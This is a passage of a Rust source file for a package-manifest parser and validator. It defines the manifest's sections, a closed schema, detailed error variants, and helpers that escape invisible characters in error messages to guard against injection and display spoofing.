//! # mosaic-package-manifest
//!
//! Parser and validator for `mosaic-package.toml` files, the manifest format
//! defined in **UI29 §4.1 / §4.2** (Mosaic Primitive Kernel — package layer).
//!
//! ## Why a manifest at all?
//!
//! The Mosaic primitive kernel needs to know three things before it can load
//! a package off disk:
//!
//! 1. **Who is this package?**            → `[package]` (name, version, …)
//! 2. **What does it publish?**           → `[components]` (PascalCase exports)
//! 3. **What does it need from me?**      → `[dependencies]` and `[kernel]`
//!
//! Those core sections plus optional `[styles]`, `[app]`, and `[host_assets]`
//! metadata answer those questions, and **nothing else** is permitted to
//! depend on file layout or directory scanning. The manifest is the single
//! source of truth for what a package is.
//!
//! ## Worked example
//!
//! ```
//! use mosaic_package_manifest::parse;
//!
//! let src = r#"
//! [package]
//! name = "mosaic-pkg-grid"
//! version = "0.1.0"
//! description = "Spreadsheet-style data grid"
//! license = "MIT OR Apache-2.0"
//!
//! [components]
//! exports = ["Grid", "Cell", "Column"]
//!
//! [dependencies]
//!
//! [kernel]
//! version = "1"
//! "#;
//!
//! let pkg = parse(src).expect("manifest valid");
//! assert_eq!(pkg.package.name, "mosaic-pkg-grid");
//! assert_eq!(pkg.components.exports, vec!["Grid", "Cell", "Column"]);
//! assert!(pkg.dependencies.is_empty());
//! assert_eq!(pkg.kernel.version, "1");
//! ```
//!
//! ## The validation philosophy
//!
//! This parser performs **structural** validation, not **interpretive**
//! validation.  That is:
//!
//! - It rejects `package.name = "Mosaic_Grid"` because the *shape* is wrong
//!   (kebab-case violation).
//! - It does **not** reject `package.license = "definitely a license"`
//!   because the meaning of that string belongs to the SPDX validator, not
//!   to the manifest parser.
//!
//! This boundary makes the parser cheap, testable, and stable: it never
//! needs to know about real-world identifiers, only about character classes.
//!
//! ## Error model in one table
//!
//! | Variant                 | Triggered by                                          |
//! |-------------------------|--------------------------------------------------------|
//! | `TomlSyntax`            | not valid TOML, or a value of the wrong type (one line) |
//! | `NotARegularFile`       | `parse_path` was given a directory, pipe or device    |
//! | `FileTooLarge`          | a manifest file longer than 256 KiB (`parse_path`)    |
//! | `TooDeeplyNested`       | brackets, braces and key dots nesting past 16         |
//! | `DottedKeyTooLong`      | a dotted key or header of more than 4 parts           |
//! | `UnknownKey`            | a table or key the schema does not list (UI29 §4.2.1) |
//! | `NotATable`             | a table written as some other kind of value           |
//! | `UnknownBackend`        | a host entry's `backend` is not on the roster         |
//! | `MissingField`          | a required `[section].field` is absent                |
//! | `InvalidPackageName`    | `package.name` or a dependency key not kebab-case, or over 214 bytes |
//! | `InvalidComponentName`  | an entry in `components.exports` not PascalCase       |
//! | `InvalidKernelVersion`  | `kernel.version` is anything other than `"1"`         |
//! | `InvalidSemverString`   | `package.version` or a dependency value not strict SemVer |
//! | `UnsupportedVersionRequirement` | a dependency value uses `~`, `>=`, `*`, a range, … |
//! | `InvalidInitialWindowSize` | either `[app]` initial-window dimension is zero |
//! | `InvalidDisplayName`    | `[app].display-name` is empty, too long, or has control characters |
//! | `InvalidBundleIdentifier` | `[app].bundle-identifier` is not reverse DNS |
//! | `InvalidLayoutRule`     | an `[[app.layouts]]` rule could not work (UI48 §7.2) |
//! | `InvalidStylePath`      | `[styles].token_palette` is not a safe relative JSON path |
//! | `InvalidStyleVersion`   | `[styles].version` is anything other than `1` or `2` |
//! | `DuplicateHostEffectHandler` | two `[host_effects].handlers` for one backend |
//! | `HostEffectFileWithoutHandler` | a `[host_effects].files` backend declares no handler |
//! | `InvalidHostEffectTarget` | a `[host_effects].files` target is not a plain relative path |
//! | `InvalidHostAssetPath` | a `[host_assets].files` source/target is not a plain relative path |
//!
//! Each error is *one cause, one variant* — no compound errors, no batched
//! collection.  The first thing wrong with the manifest is the only thing
//! the caller hears about; fixing it and re-running is the workflow.
//!
//! ## The schema is closed
//!
//! An unknown table or key is an error, with the closest valid name when one
//! is close: `` `[package]` has no key `licence`; did you mean `license`? ``
//! The list of what exists, and the rule, are in `schema.rs`.
//!
//! ## Versions are the one place the parser interprets
//!
//! A `[dependencies]` value is a *requirement*, and a requirement the
//! resolver cannot evaluate is worse than none: it reads like a promise
//! and checks nothing. So the parser goes one step past shape here and
//! accepts exactly the two forms the resolver implements — a bare version
//! (caret) and `=version` (exact) — refusing `~`, `>=`, `*` and ranges
//! with their own error. See the [`version`] module, and
//! mosaic-package-publishing-v1 §7.4.

mod backends;
pub mod layouts;
mod nesting;
mod open;
mod schema;
mod syntax;
pub mod version;

pub use backends::{ANDROID_BACKEND, BACKENDS};
pub use version::{PreReleaseId, Version, VersionReq, VersionReqError};

use std::collections::{HashMap, HashSet};
use std::fs;
use std::io::{ErrorKind, Read};
use std::path::Path;

use serde::Deserialize;

// ---------------------------------------------------------------------------
// Public IR
// ---------------------------------------------------------------------------

/// A fully parsed and validated `mosaic-package.toml`.
///
/// Every field on every nested struct has already been syntactically checked
/// by the time you hold one of these — you can hand it to the kernel loader
/// without re-validating.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct MosaicPackage {
    pub package: PackageMeta,
    pub components: ComponentsSection,
    pub dependencies: HashMap<String, String>,
    pub styles: StylesSection,
    pub app: AppSection,
    pub host_assets: HostAssetsSection,
    pub host_effects: HostEffectsSection,
    pub kernel: KernelSection,
}

/// Optional package-owned style resources.
///
/// `token_palette` is a package-relative path to a schema-v1 Mosaic token
/// palette. Package builders treat it as this package's design-system
/// defaults; a consuming package and an explicit application palette may
/// override those values without copying the file.
///
/// `version` is the mosstyle language version the package's `.msl` files are
/// written in (UI90 §4 step 1). `1`, the default, is today's open,
/// string-valued language. `2` opts into the closed, typed property table
/// (UI90 §3.1), so a property or value v2 does not accept fails the build.
/// A v1 package compiles as before and reports those findings as warnings.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct StylesSection {
    pub token_palette: Option<String>,
    pub version: u8,
}

impl Default for StylesSection {
    fn default() -> Self {
        Self {
            token_palette: None,
            version: 1,
        }
    }
}

/// Optional metadata for the generated application shell.
///
/// This is deliberately separate from component layout: the same component
/// can be embedded in a host-owned surface or mounted as the root of a desktop
/// project shell. Only the latter owns a window whose initial size can be
/// chosen here.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct AppSection {
    pub initial_window_size: Option<WindowSize>,
    /// The name an installed app shows under its icon (UI32, UI89).
    pub display_name: Option<String>,
    /// The installed app's reverse-DNS identity (UI32, UI89).
    pub bundle_identifier: Option<String>,
    /// `[[app.layouts]]`: which environment selects which layout variant, in
    /// order (UI48 §7.2). Empty means the conventional names select themselves;
    /// see [`layouts::effective_layout_rules`].
    pub layouts: Vec<layouts::LayoutRule>,
}

/// A desktop window's initial logical-pixel dimensions.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct WindowSize {
    pub width: u32,
    pub height: u32,
}

/// The `[package]` table: identity + metadata.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PackageMeta {
    /// Kebab-case identifier, e.g. `mosaic-pkg-grid`.
    pub name: String,
    /// Semver-like string, e.g. `0.1.0` or `1.2.3-rc.4`.
    pub version: String,
    /// Free-text human description; just needs to be non-empty.
    pub description: String,
    /// SPDX expression or any non-empty string the publisher chose.
    pub license: String,
}

/// The `[components]` table: PascalCase exports list.
///
/// An empty list is allowed — a package may be metadata-only (e.g. a
/// dependency aggregator that re-exports via its own dependencies).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ComponentsSection {
    pub exports: Vec<String>,
}

/// Optional files a package wants copied into generated host project shells,
/// and the third-party dependencies those files need in order to compile.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct HostAssetsSection {
    pub files: Vec<HostAsset>,
    /// Dependencies a host asset needs, which the generated project would not
    /// otherwise declare.
    ///
    /// `[host_assets]` lets a package replace a generated host file, but until
    /// now gave it no way to say what that replacement *needs*. So a host asset
    /// importing a library outside the emitter's own set produced a project
    /// that could not compile, and the only fix was patching the generated
    /// build file out of band.
    ///
    /// Engram hit exactly that: its Compose host imports `org.json`, the
    /// emitted `build.gradle.kts` never declared it, and the emitted Compose
    /// project had therefore **never compiled** without a PowerShell script
    /// editing it afterwards — which meant the Linux CI runner could not build
    /// it at all.
    pub dependencies: Vec<HostAssetDependency>,
}

/// One third-party dependency a host asset needs, for one backend.
///
/// `coordinate` is passed through verbatim in whatever form the backend's
/// package manager expects — a Maven coordinate for Compose, an npm
/// name-and-range for Electron. The manifest deliberately does not try to model
/// every ecosystem's version syntax; it carries the string the generated build
/// file needs.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HostAssetDependency {
    pub backend: String,
    pub coordinate: String,
}

/// A single package-relative file copy into one backend output directory.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HostAsset {
    pub backend: String,
    pub source: String,
    pub target: String,
}

/// Optional per-backend effect handlers, and the files that implement them.
///
/// `[host_assets]` already lets a package put a file into a generated project,
/// but nothing generated ever *calls* into one. Every host template can answer
/// an `Effect`, and an application can emit one, and until this section existed
/// there was no way to connect the two: the entry point that would install a
/// handler — `main.cpp`, `Main.kt` — is generated, so package code cannot reach
/// it. See UI47 §5.4a for the gap and §5.5 for this design.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct HostEffectsSection {
    /// Files copied into the backend output directory **and added to that
    /// backend's build source list**.
    ///
    /// The second half matters on the backends whose builds name their sources
    /// explicitly. Qt's generated `CMakeLists.txt` lists `main.cpp` and
    /// `MosaicHost.cpp`/`.h`, and XAML's project is the same shape, so a file
    /// merely copied in is never compiled there — and those are the backends a
    /// handler has to reach.
    ///
    /// Not, as an earlier draft of this comment claimed, because `[host_assets]`
    /// can never append a source: it can, on React and HTML through
    /// `activate_react_host_asset` / `activate_html_host_asset`, and implicitly
    /// wherever SwiftPM or Gradle compiles a directory.
    pub files: Vec<HostEffectFile>,
    /// At most one handler per backend.
    pub handlers: Vec<HostEffectHandler>,
}

/// One package-relative file copy into one backend output directory, which the
/// generated build is also told to compile.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HostEffectFile {
    pub backend: String,
    pub source: String,
    pub target: String,
}

/// How one backend's generated entry point installs the package's handler.
///
/// `install` names the symbol the entry point calls. What it receives differs
/// per backend, and deliberately: the host is passed where there is an instance
/// to pass, and not where there is not — XAML's generated host is a static
/// class, so its handler reaches it by name. UI47 §5.5.3 carries the table.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HostEffectHandler {
    pub backend: String,
    /// Optional, and backend-interpreted: a C++ `#include`, a Dart `import`,
    /// or nothing at all where the symbol is already in scope.
    pub include: Option<String>,
    pub install: String,
    /// The effect kinds this handler answers (UI87 §7.2), or `None` for the
    /// original meaning: every kind that is not a standard platform kind.
    ///
    /// The generated entry point routes each effect by kind: a claimed kind
    /// goes to this handler; a standard kind (`files.open`, `files.save`) to
    /// the platform library Mosaic ships; anything else is failed by the host.
    /// Claiming a standard kind overrides the platform library for it.
    pub kinds: Option<Vec<String>>,
}

/// The `[kernel]` table: which ABI version of the primitive kernel this
/// package targets.  Currently only `"1"` is recognized.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct KernelSection {
    pub version: String,
}

// ---------------------------------------------------------------------------
// Errors
// ---------------------------------------------------------------------------

/// Everything that can go wrong while parsing a manifest.
///
/// Each variant maps to exactly one structural failure mode; see the table
/// in the crate-level docs for the full mapping.
#[derive(Clone, PartialEq, Eq)]
pub enum ManifestError {
    /// The file [`parse_path`] was given is longer than `limit` bytes
    /// ([`MAX_MANIFEST_BYTES`]).
    FileTooLarge { limit: usize },
    /// The path [`parse_path`] was given exists, but is not a regular file: a
    /// directory, a device or a pipe.
    NotARegularFile,
    /// The TOML did not even parse.  Payload is `toml::de::Error::to_string()`.
    TomlSyntax(String),
    /// Tables and arrays nested past `limit`, counting brackets, braces and
    /// the dots of dotted keys. Refused before the TOML reader sees the text,
    /// because deep nesting overflows its stack.
    TooDeeplyNested { limit: usize },
    /// A dotted key or table header of more than `limit` parts.
    DottedKeyTooLong { limit: usize },
    /// A table or key the closed schema does not list (UI29 §4.2.1). `table`
    /// is the dotted path of the table it was written in (empty for the top
    /// level), `key` the whole key as written, and `suggestion` the valid key
    /// it was probably meant to be.
    UnknownKey {
        table: String,
        key: String,
        suggestion: Option<String>,
    },
    /// A table was written as some other kind of value, such as
    /// `kernel = ["1"]`. `array` says whether it should be `[[table]]`.
    NotATable { table: String, array: bool },
    /// A `backend` value in a `[[host_assets.*]]` or `[[host_effects.*]]`
    /// entry that no backend answers to (UI29 §4.2.1), so the entry would
    /// have matched nothing. `table` is the dotted path of the table and
    /// `suggestion` the closest accepted name.
    UnknownBackend {
        table: String,
        backend: String,
        suggestion: Option<String>,
    },
    /// A required field was absent.  E.g. `[package]` table missing entirely,
    /// or `version` missing from `[package]`.
    MissingField { section: String, field: String },
    /// A package name (in `[package].name` or a key under `[dependencies]`)
    /// did not match the kebab-case regex, or is longer than
    /// [`MAX_PACKAGE_NAME_BYTES`]. The payload is the whole name (at most
    /// the pattern's 1 MiB input limit); the message prints a bounded
    /// prefix of a name past the cap.
    InvalidPackageName(String),
    /// A component export name was not PascalCase.
    InvalidComponentName(String),
    /// `kernel.version` was something other than `"1"`.
    InvalidKernelVersion(String),
    /// A version string (in `[package].version` or a `[dependencies]` value)
    /// was not strict SemVer 2.0.0 without build metadata (see [`Version`]).
    InvalidSemverString(String),
    /// A `[dependencies]` value used a requirement form v1 does not support:
    /// an operator (`~`, `^`, `>=`, `<`), a wildcard (`*`, `1.x`), a partial
    /// version (`1.2`) or a range (`>=1, <2`). Only a bare version (caret)
    /// and `=version` (exact) are accepted (mosaic-package-publishing-v1
    /// §7.4).
    UnsupportedVersionRequirement {
        dependency: String,
        requirement: String,
    },
    /// `[app]` declared a desktop window outside the portable positive
    /// signed-32-bit range accepted by every target window API.
    InvalidInitialWindowSize { width: u32, height: u32 },
    /// `[app].display-name` was empty, over 64 characters, or contained a
    /// control character.
    InvalidDisplayName(String),
    /// `[app].bundle-identifier` was not reverse DNS: two or more
    /// dot-separated parts of ASCII letters, digits and `-`, at most 155
    /// characters.
    InvalidBundleIdentifier(String),
    /// An `[[app.layouts]]` rule names an unknown axis or value, repeats a
    /// variant, or could hide the rules after it.
    InvalidLayoutRule(String),
    /// `[styles].token_palette` was not a safe, portable package-relative
    /// JSON path.
    InvalidStylePath(String),
    /// `[styles].version` was not `1` or `2` (UI90 §4 step 1).
    InvalidStyleVersion(i64),
    /// A `[host_effects]` `install` symbol was not a plausible identifier.
    ///
    /// It is interpolated verbatim into generated source as a call expression,
    /// so an unshaped string is an arbitrary statement in someone's entry point.
    InvalidHostEffectSymbol(String),
    /// A `[host_effects]` handler's `kinds` entry was not a plausible effect
    /// kind, the list was empty, or it named a kind twice.
    ///
    /// Kinds are interpolated into generated source as string literals, so
    /// they are held to a shape as tight as `install`'s.
    InvalidHostEffectKind(String),
    /// A `[host_effects]` `include` was not a plausible header or import.
    ///
    /// It lands inside `#include "..."`, so a quote and a newline rewrite the
    /// translation unit.
    InvalidHostEffectInclude(String),
    /// A `[host_assets]` `source` or `target` was not a plain relative path.
    ///
    /// The target is interpolated into generated JavaScript by two emitters, so
    /// an unshaped value is code injection rather than an odd filename.
    InvalidHostAssetPath { field: String, value: String },
    /// A `[host_effects]` `target` was not a plain relative file path.
    ///
    /// It is interpolated into the generated build file, so an unshaped value is
    /// build-script injection rather than merely an odd filename.
    InvalidHostEffectTarget(String),
    /// A crate-owned manifest shape pattern could not be compiled under its
    /// checked source and compiler budgets.
    RegexCompileError { rule: String, message: String },
    /// A field exceeded the checked matcher budget while testing a fixed shape.
    RegexMatchError {
        rule: String,
        resource: ManifestRegexMatchResource,
        message: String,
    },
    /// A `[host_effects]` entry used `*` as its backend.
    ///
    /// `[host_assets]` accepts `*` because copying one file to every backend is
    /// meaningful. Installing one handler everywhere is not: the install
    /// contract differs per backend by design -- the host is passed where there
    /// is an instance and not where there is not -- so one symbol cannot serve
    /// all five. Refused rather than silently matching nothing.
    HostEffectWildcardBackend { section: String },
    /// Two `[host_effects].files` entries write the same target for one backend.
    ///
    /// The later copy wins and the earlier file is silently not what gets
    /// compiled -- the same last-wins hazard refused for handlers.
    DuplicateHostEffectFile { backend: String, target: String },
    /// Two `[host_effects].handlers` entries named the same backend.
    ///
    /// Refused rather than last-wins: both would be installed, the second would
    /// overwrite the first's registration, and the first's effects would go
    /// unanswered -- which is the failure the whole mechanism exists to prevent.
    DuplicateHostEffectHandler { backend: String },
    /// A `[host_effects].files` entry names a backend with no handler, so the
    /// emitter would copy and compile a file nothing calls into.
    HostEffectFileWithoutHandler { backend: String, source: String },
}

/// Match-time budget or infrastructure category for a checked manifest rule.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ManifestRegexMatchResource {
    InputBytes,
    DecodeSteps,
    MatchSteps,
    LiveThreads,
    WorkingMemoryBytes,
    Accounting,
    Allocation,
}

/// The longest message an error prints, in bytes. Errors quote what the
/// author wrote, and what the author wrote can be any size.
const MAX_ERROR_MESSAGE_BYTES: usize = 1024;

/// Of a message that is too long, how much of its end to keep. A TOML syntax
/// error ends with the offending line, and other messages say what was wrong
/// with a value after quoting it.
const KEPT_TAIL_BYTES: usize = 200;

/// Whether `c` changes how a line is read without being seen: the Unicode
/// categories Cc (controls), Cf (format characters), Zl and Zp (line and
/// paragraph separators).
///
/// The last three are the ones `char::is_control` misses. A right-to-left
/// override (U+202E) makes a terminal show a message backwards from that
/// point, U+2028 starts a new line in many viewers, and a zero-width space
/// makes two different names look the same. The standard library has no
/// category test, so the ranges are written out; a test compares them with
/// every scalar value.
fn is_invisible(c: char) -> bool {
    c.is_control()
        || matches!(
            c,
            '\u{ad}'
                | '\u{600}'..='\u{605}'
                | '\u{61c}'
                | '\u{6dd}'
                | '\u{70f}'
                | '\u{890}'..='\u{891}'
                | '\u{8e2}'
                | '\u{180e}'
                | '\u{200b}'..='\u{200f}'
                | '\u{2028}'..='\u{202e}'
                | '\u{2060}'..='\u{2064}'
                | '\u{2066}'..='\u{206f}'
                | '\u{feff}'
                | '\u{fff9}'..='\u{fffb}'
                | '\u{110bd}'
                | '\u{110cd}'
                | '\u{13430}'..='\u{1343f}'
                | '\u{1bca0}'..='\u{1bca3}'
                | '\u{1d173}'..='\u{1d17a}'
                | '\u{e0001}'
                | '\u{e0020}'..='\u{e007f}'
        )
}

/// `message` made safe to print: invisible characters escaped, and the middle
/// left out if it is over the limit.
///
/// Messages quote what the author wrote, so a raw escape sequence could drive
/// the terminal that shows them, and a raw newline could forge a line of
/// output. `keep_layout` keeps newlines and tabs, and is only for the pretty
/// debug form, whose layout is ours: the strings inside it are already
/// escaped.
fn bounded(message: String, keep_layout: bool) -> String {
    const GAP: &str = " [...] ";
    let mut message: String =
        message
            .chars()
            .fold(String::with_capacity(message.len()), |mut out, c| {
                if is_invisible(c) && !(keep_layout && matches!(c, '\n' | '\t')) {
                    out.extend(c.escape_default());
                } else {
                    out.push(c);
                }
                out
            });
    if message.len() <= MAX_ERROR_MESSAGE_BYTES {
        return message;
    }
    let mut head = MAX_ERROR_MESSAGE_BYTES - KEPT_TAIL_BYTES - GAP.len();
    while !message.is_char_boundary(head) {
        head -= 1;
    }
    let mut tail = message.len() - KEPT_TAIL_BYTES;
    while !message.is_char_boundary(tail) {
        tail += 1;
    }
    message.replace_range(head..tail, GAP);
    message
}

/// Text from the manifest as a message may hold it: escaped, and cut after
/// `max_chars` characters.
///
/// Messages put what was written in backticks, so a backtick in it is
/// escaped too: otherwise a value could close the quote and write the rest of
/// the message itself. **Every** value a message quotes goes through here.
fn escaped(text: &str, max_chars: usize) -> String {
    let mut out = String::new();
    for c in text.chars().take(max_chars) {
        match c {
            '`' => out.push_str("\\u{60}"),
            _ => out.extend(c.escape_debug()),
        }
    }
    if text.chars().nth(max_chars).is_some() {
        out.push_str("...");
    }
    out
}

/// A key or a name in a message: the first 64 characters, [`escaped`].
fn shown(key: &str) -> String {
    escaped(key, 64)
}

/// A value in a message, [`escaped`]. Values are paths, versions and symbols,
/// so more is kept than of a key: as much as the longest valid package name,
/// which is printed whole.
pub(crate) fn quoted(value: &str) -> String {
    escaped(value, MAX_PACKAGE_NAME_BYTES)
}

/// `[table]` or `[[table]]`.
fn header(table: &str, array: bool) -> String {
    if array {
        format!("[[{table}]]")
    } else {
        format!("[{table}]")
    }
}

/// The message for [`ManifestError::UnknownKey`].
fn unknown_key_message(table: &str, key: &str, suggestion: Option<&str>) -> String {
    let top = table.is_empty();
    let schema = schema::lookup(table);
    let array = schema.is_some_and(|s| s.shape == schema::Shape::ArrayOfTables);
    // At the top level every valid key is a table, so show names as tables.
    let name = |key: &str| {
        if top {
            format!("`[{key}]`")
        } else {
            format!("`{key}`")
        }
    };
    let subject = if top {
        format!(
            "the manifest's top level has no table {}",
            name(&shown(key))
        )
    } else {
        format!(
            "`{}` has no key {}",
            header(table, array),
            name(&shown(key))
        )
    };
    match suggestion {
        Some(meant) => format!("{subject}; did you mean {}?", name(meant)),
        None => {
            let keys: Vec<String> = schema
                .map(|s| s.keys.iter().map(|key| name(key)).collect())
                .unwrap_or_default();
            format!("{subject}; its keys are {}", keys.join(", "))
        }
    }
}

/// The message for [`ManifestError::UnknownBackend`].
fn unknown_backend_message(table: &str, backend: &str, suggestion: Option<&str>) -> String {
    // Every accepted name is ASCII, so anything else is escaped: `reаct`
    // with a Cyrillic `а` must not read as `react`.
    let echoed: String = shown(backend)
        .chars()
        .map(|c| {
            if c.is_ascii() {
                c.to_string()
            } else {
                c.escape_unicode().to_string()
            }
        })
        .collect();
    let subject = format!("`[[{table}]]` has no backend `{echoed}`");
    if let Some(meant) = suggestion {
        return format!("{subject}; did you mean `{meant}`?");
    }
    let also = match table {
        "host_assets.files" => backends::Also::Wildcard,
        "host_effects.files" | "host_effects.handlers" => backends::Also::Android,
        _ => backends::Also::Nothing,
    };
    let names: Vec<String> = backends::accepted(also)
        .iter()
        .map(|name| format!("`{name}`"))
        .collect();
    format!("{subject}; its backends are {}", names.join(", "))
}

/// The longest error `Debug` form is the same as the longest message.
///
/// `derive(Debug)` would print every field in full, and `Debug` reaches logs
/// as readily as `Display` does (`unwrap`, `{:?}` in a wrapping error). So it
/// is written out: the same text derive gave, then bounded like the message.
impl std::fmt::Debug for ManifestError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        // `{:#?}` lays fields out over lines; those newlines are ours.
        let pretty = f.alternate();
        let text = if pretty {
            format!("{:#?}", Fields(self))
        } else {
            format!("{:?}", Fields(self))
        };
        f.write_str(&bounded(text, pretty))
    }
}

/// What `derive(Debug)` would print, before bounding.
struct Fields<'a>(&'a ManifestError);

impl std::fmt::Debug for Fields<'_> {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        use ManifestError as E;
        // No wildcard arm: a new variant does not compile until it is here.
        match self.0 {
            E::FileTooLarge { limit } => f
                .debug_struct("FileTooLarge")
                .field("limit", limit)
                .finish(),
            E::NotARegularFile => f.write_str("NotARegularFile"),
            E::TomlSyntax(value) => f.debug_tuple("TomlSyntax").field(value).finish(),
            E::TooDeeplyNested { limit } => f
                .debug_struct("TooDeeplyNested")
                .field("limit", limit)
                .finish(),
            E::DottedKeyTooLong { limit } => f
                .debug_struct("DottedKeyTooLong")
                .field("limit", limit)
                .finish(),
            E::UnknownKey {
                table,
                key,
                suggestion,
            } => f
                .debug_struct("UnknownKey")
                .field("table", table)
                .field("key", key)
                .field("suggestion", suggestion)
                .finish(),
            E::NotATable { table, array } => f
                .debug_struct("NotATable")
                .field("table", table)
                .field("array", array)
                .finish(),
            E::UnknownBackend {
                table,
                backend,
                suggestion,
            } => f
                .debug_struct("UnknownBackend")
                .field("table", table)
                .field("backend", backend)
                .field("suggestion", suggestion)
                .finish(),
            E::MissingField { section, field } => f
                .debug_struct("MissingField")
                .field("section", section)
                .field("field", field)
                .finish(),
            E::InvalidPackageName(value) => {
                f.debug_tuple("InvalidPackageName").field(value).finish()
            }
            E::InvalidComponentName(value) => {
                f.debug_tuple("InvalidComponentName").field(value).finish()
            }
            E::InvalidKernelVersion(value) => {
                f.debug_tuple("InvalidKernelVersion").field(value).finish()
            }
            E::InvalidSemverString(value) => {
                f.debug_tuple("InvalidSemverString").field(value).finish()
            }
            E::UnsupportedVersionRequirement {
                dependency,
                requirement,
            } => f
                .debug_struct("UnsupportedVersionRequirement")
                .field("dependency", dependency)
                .field("requirement", requirement)
                .finish(),
            E::InvalidInitialWindowSize { width, height } => f
                .debug_struct("InvalidInitialWindowSize")
                .field("width", width)
                .field("height", height)
                .finish(),
            E::InvalidDisplayName(value) => {
                f.debug_tuple("InvalidDisplayName").field(value).finish()
            }
            E::InvalidBundleIdentifier(value) => f
                .debug_tuple("InvalidBundleIdentifier")
                .field(value)
                .finish(),
            E::InvalidLayoutRule(value) => f.debug_tuple("InvalidLayoutRule").field(value).finish(),
            E::InvalidStylePath(value) => f.debug_tuple("InvalidStylePath").field(value).finish(),
            E::InvalidStyleVersion(value) => {
                f.debug_tuple("InvalidStyleVersion").field(value).finish()
            }
            E::InvalidHostEffectSymbol(value) => f
                .debug_tuple("InvalidHostEffectSymbol")
                .field(value)
                .finish(),
            E::InvalidHostEffectKind(value) => {
                f.debug_tuple("InvalidHostEffectKind").field(value).finish()
            }
            E::InvalidHostEffectInclude(value) => f
                .debug_tuple("InvalidHostEffectInclude")
                .field(value)
                .finish(),
            E::InvalidHostAssetPath { field, value } => f
                .debug_struct("InvalidHostAssetPath")
                .field("field", field)
                .field("value", value)
                .finish(),
            E::InvalidHostEffectTarget(value) => f
                .debug_tuple("InvalidHostEffectTarget")
                .field(value)
                .finish(),
            E::RegexCompileError { rule, message } => f
                .debug_struct("RegexCompileError")
                .field("rule", rule)
                .field("message", message)
                .finish(),
            E::RegexMatchError {
                rule,
                resource,
                message,
            } => f
                .debug_struct("RegexMatchError")
                .field("rule", rule)
                .field("resource", resource)
                .field("message", message)
                .finish(),
            E::HostEffectWildcardBackend { section } => f
                .debug_struct("HostEffectWildcardBackend")
                .field("section", section)
                .finish(),
            E::DuplicateHostEffectFile { backend, target } => f
                .debug_struct("DuplicateHostEffectFile")
                .field("backend", backend)
                .field("target", target)
                .finish(),
            E::DuplicateHostEffectHandler { backend } => f
                .debug_struct("DuplicateHostEffectHandler")
                .field("backend", backend)
                .finish(),
            E::HostEffectFileWithoutHandler { backend, source } => f
                .debug_struct("HostEffectFileWithoutHandler")
                .field("backend", backend)
                .field("source", source)
                .finish(),
        }
    }
}

impl std::fmt::Display for ManifestError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&bounded(Unbounded(self).to_string(), false))
    }
}

/// Each variant's message in full; [`ManifestError`]'s own `Display` bounds it.
struct Unbounded<'a>(&'a ManifestError);

impl std::fmt::Display for Unbounded<'_> {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self.0 {
            ManifestError::TooDeeplyNested { limit } => write!(
                f,
                "tables and arrays are nested more than {limit} deep, counting \
                 brackets, braces and the dots of dotted keys"
            ),
            ManifestError::DottedKeyTooLong { limit } => {
                write!(f, "a dotted key has more than {limit} parts")
            }
            ManifestError::UnknownKey {
                table,
                key,
                suggestion,
            } => f.write_str(&unknown_key_message(table, key, suggestion.as_deref())),
            ManifestError::NotATable { table, array } => write!(
                f,
                "`{}` must be {}",
                header(table, *array),
                if *array {
                    "an array of tables"
                } else {
                    "a table"
                }
            ),
            ManifestError::UnknownBackend {
                table,
                backend,
                suggestion,
            } => f.write_str(&unknown_backend_message(
                table,
                backend,
                suggestion.as_deref(),
            )),
            ManifestError::FileTooLarge { limit } => {
                write!(f, "the manifest is larger than {limit} bytes")
            }
            ManifestError::NotARegularFile => {
                f.write_str("the manifest is not a regular file")
            }
            ManifestError::TomlSyntax(e) => write!(f, "TOML syntax error: {e}"),
            ManifestError::MissingField { section, field } => {
                write!(f, "missing required field [{section}].{field}")
            }
            ManifestError::InvalidPackageName(n) if n.len() > MAX_PACKAGE_NAME_BYTES => {
                // A name past the cap can be up to 1 MiB: print the first
                // 64 characters (on a character boundary) and the length.
                let prefix = shown(&n.chars().take(64).collect::<String>());
                write!(
                    f,
                    "invalid package name `{prefix}…` ({} bytes; a package name is at most \
                     {MAX_PACKAGE_NAME_BYTES} bytes)",
                    n.len()
                )
            }
            ManifestError::InvalidPackageName(n) => {
                write!(
                    f,
                    "invalid package name `{}` (must be kebab-case starting with a letter)",
                    quoted(n)
                )
            }
            ManifestError::InvalidComponentName(n) => {
                write!(f, "invalid component name `{}` (must be PascalCase)", quoted(n))
            }
            ManifestError::InvalidKernelVersion(v) => {
                write!(
                    f,
                    "invalid kernel version `{}` (only \"1\" is currently supported)",
                    quoted(v)
                )
            }
            ManifestError::InvalidSemverString(v) => write!(
                f,
                "invalid version string `{}` (must be strict SemVer, e.g. `0.16.0` or `1.0.0-rc.1`)",
                quoted(v)
            ),
            ManifestError::UnsupportedVersionRequirement {
                dependency,
                requirement,
            } => write!(
                f,
                "unsupported version requirement `{dependency} = \"{requirement}\"`: \
                 write a bare version such as \"0.16.0\" (compatible releases) or \
                 \"=0.16.0\" (exactly that release); operators, wildcards and \
                 ranges are not supported",
                dependency = quoted(dependency),
                requirement = quoted(requirement)
            ),
            ManifestError::InvalidInitialWindowSize { width, height } => write!(
                f,
                "invalid `[app]` initial window size {width}x{height} (both dimensions must be between 1 and 2147483647)"
            ),
            ManifestError::InvalidDisplayName(name) => write!(
                f,
                "invalid `[app]` display-name \"{}\" (1 to 64 characters, no control characters)",
                quoted(name)
            ),
            ManifestError::InvalidBundleIdentifier(identifier) => write!(
                f,
